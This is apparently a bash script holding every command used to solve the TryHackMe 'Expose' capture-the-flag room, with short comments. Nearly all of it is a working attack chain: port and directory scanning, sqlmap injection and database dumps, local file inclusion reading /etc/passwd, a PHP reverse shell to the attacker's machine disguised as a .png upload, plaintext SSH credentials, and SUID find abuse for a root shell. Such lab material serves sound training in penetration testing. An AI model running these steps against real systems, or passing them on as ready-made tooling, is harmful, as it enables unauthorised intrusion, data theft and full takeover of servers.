#!/usr/bin/env bash
# Expose | TryHackMe — all commands used, in the order run.
# Target IP changed across sessions; replace 10.81.130.41 / 10.81.70.123 (AttackBox)
# with the current room IPs before reusing.

TARGET=10.81.130.41
ATTACKBOX=10.81.70.123

# --- 1. Full port scan (web server wasn't on 80/443) ---------------------
nmap -sV -sC -p- --min-rate 5000 "$TARGET"

# --- 2. Directory brute-force on the real port (1337) ---------------------
gobuster dir -u "http://$TARGET:1337/" \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,txt -t 50

# --- 3. Check the decoy /admin/ page's JS bundle (it's just Typewriter.js) -
curl "http://$TARGET:1337/admin/assets/core.js"

# --- 4. Fuzz numbered admin_<n> folders to find the real portal -----------
echo 'admin_{GOBUSTER}' > pattern.txt
seq 0 999 > numbers.txt
gobuster dir -u "http://$TARGET:1337/" -w numbers.txt -p pattern.txt -t 50

# --- 5. Confirm SQL injection on the real login (email param, POST) -------
sqlmap -u "http://$TARGET:1337/admin_101/includes/user_login.php" \
  --data "email=hacker@root.thm&password=test" \
  -p email --batch --dbs

# --- 6. Dump the application database ('expose') ---------------------------
sqlmap -u "http://$TARGET:1337/admin_101/includes/user_login.php" \
  --data "email=hacker@root.thm&password=test" \
  -p email --batch -D expose --dump

# --- 7. Find the hidden LFI hint in the raw HTML (display:none span) ------
curl -s "http://$TARGET:1337/file1010111/index.php" \
  -d "password=easytohack" | grep -iE "none|hidden|GET"

# --- 8. Exploit the LFI to read /etc/passwd --------------------------------
curl -s "http://$TARGET:1337/file1010111/index.php?file=/etc/passwd" \
  -d "password=easytohack"

# isolate the user starting with 'z' required for the upload page
curl -s "http://$TARGET:1337/file1010111/index.php?file=/etc/passwd" \
  -d "password=easytohack" | grep "^z"

# --- 9. Build the PHP reverse shell, disguised with a .png extension ------
cd /root
cat > shell.php << EOF
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/${ATTACKBOX}/4444 0>&1'"); ?>
EOF
cp shell.php shell.png

# --- 10. Start the listener (run in its own terminal, before uploading) ---
nc -lvnp 4444

# --- 11. Upload shell.png via the /upload-cv00101011/ page, then in Burp: -
#   Content-Disposition: form-data; name="file"; filename="shell.png"
#     -> change to ->
#   Content-Disposition: form-data; name="file"; filename="shell.php"
#   (Content-Type: image/png left unchanged — server never checks it)
#   Forward the request, then turn Intercept off.

# --- 12. Trigger the uploaded shell (path leaked in the upload response) ---
curl "http://$TARGET:1337/upload-cv00101011/upload_thm_1001/shell.php"

# --- 13. In the netcat session: upgrade to a full TTY ----------------------
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
id

# --- 14. Find plaintext SSH credentials in zeamkish's home ----------------
cat /home/zeamkish/*.txt

# --- 15. SSH in as zeamkish and grab the user flag -------------------------
ssh "zeamkish@$TARGET"
# password: easytohack@123
cat ~/flag.txt

# --- 16. Enumerate SUID binaries for privilege escalation ------------------
find / -perm -4000 -type f 2>/dev/null
sudo -l

# --- 17. Abuse SUID find to spawn a root shell (GTFOBins) ------------------
/usr/bin/find . -exec /bin/bash -p \; -quit
whoami
cat /root/flag.txt
